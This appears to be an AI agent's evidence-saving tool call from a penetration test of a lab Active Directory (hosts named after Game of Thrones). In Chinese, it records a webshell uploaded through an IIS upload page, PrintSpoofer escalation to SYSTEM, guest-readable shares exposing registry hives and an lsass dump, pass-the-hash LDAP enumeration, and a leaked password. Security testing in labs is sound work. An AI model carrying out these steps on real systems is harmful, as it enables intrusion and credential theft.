# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","evidence_content":"首个主机立足点（CASTELBLACK 192.168.56.22）与无凭据信息泄露：\n1) IIS 上传页 http://192.168.56.22/Default.aspx 提供 \"File uploader to the upload/ folder\"，POST multipart（携带 __VIEWSTATE/__EVENTVALIDATION）上传 shell.aspx 成功，回显 \"shell.aspx has been uploaded.\"；访问 http://192.168.56.22/upload/shell.aspx?cmd=whoami 返回 \"iis apppool\\defaultapppool\"，确认 webshell 可执行任意命令。\n2) whoami /priv 显示 SeImpersonatePrivilege=Enabled；调用共享中的 PrintSpoofer64.exe -c \"cmd /c whoami \u003e C:\\shares\\all\\p22.txt\" 返回 \"[+] CreateProcessAsUser() OK\"，回读 p22.txt 内容为 \"nt authority\\system / castelblack\" → .22 已取得 NT AUTHORITY\\SYSTEM。\n3) SMB guest 空口令会话在 .22/.23 可登录并列共享：.22 共享 ADMIN$/all/C$/IPC$/public，其中 all 可读且含 sam.hive、system.hive、security.hive、lsass.dmp（88MB）、PrintSpoofer64.exe 等；.23 共享含 CertEnroll/all/public。读取 all 中 arya.txt、reg22.txt（Winlogon DefaultUserName=vagrant）、sys_check.txt（nt authority\\system）等文件成功。\n4) LDAP 以 robb.stark NT 哈希绑定 north DC 成功，枚举到域用户：Administrator、vagrant、krbtgt、arya.stark、eddard.stark、catelyn.stark、robb.stark、sansa.stark(SPN HTTP/eyrie)、brandon.stark(UAC 含 DONT_REQ_PREAUTH)、rickon.stark、hodor、jon.snow(SPN CIFS/HTTP thewall，UAC 含 TRUSTED_TO_AUTH_FOR_DELEGATION)、samwell.tarly(description=\"Samwell Tarly (Password : Heartsbane)\")、jeor.mormont、sql_svc(SPN MSSQLSvc/castelblack:1433)。\n含义：无凭据即可通过 IIS 上传页 + PrintSpoofer 取得 .22 SYSTEM；guest 可读共享泄露本地 hive 与 lsass dump；LDAP 已可完整枚举域用户与 SPN，为 Kerberoast/委派滥用提供目标。","identifier":"foothold_castelblack_system","tool_name":"bash"}
```

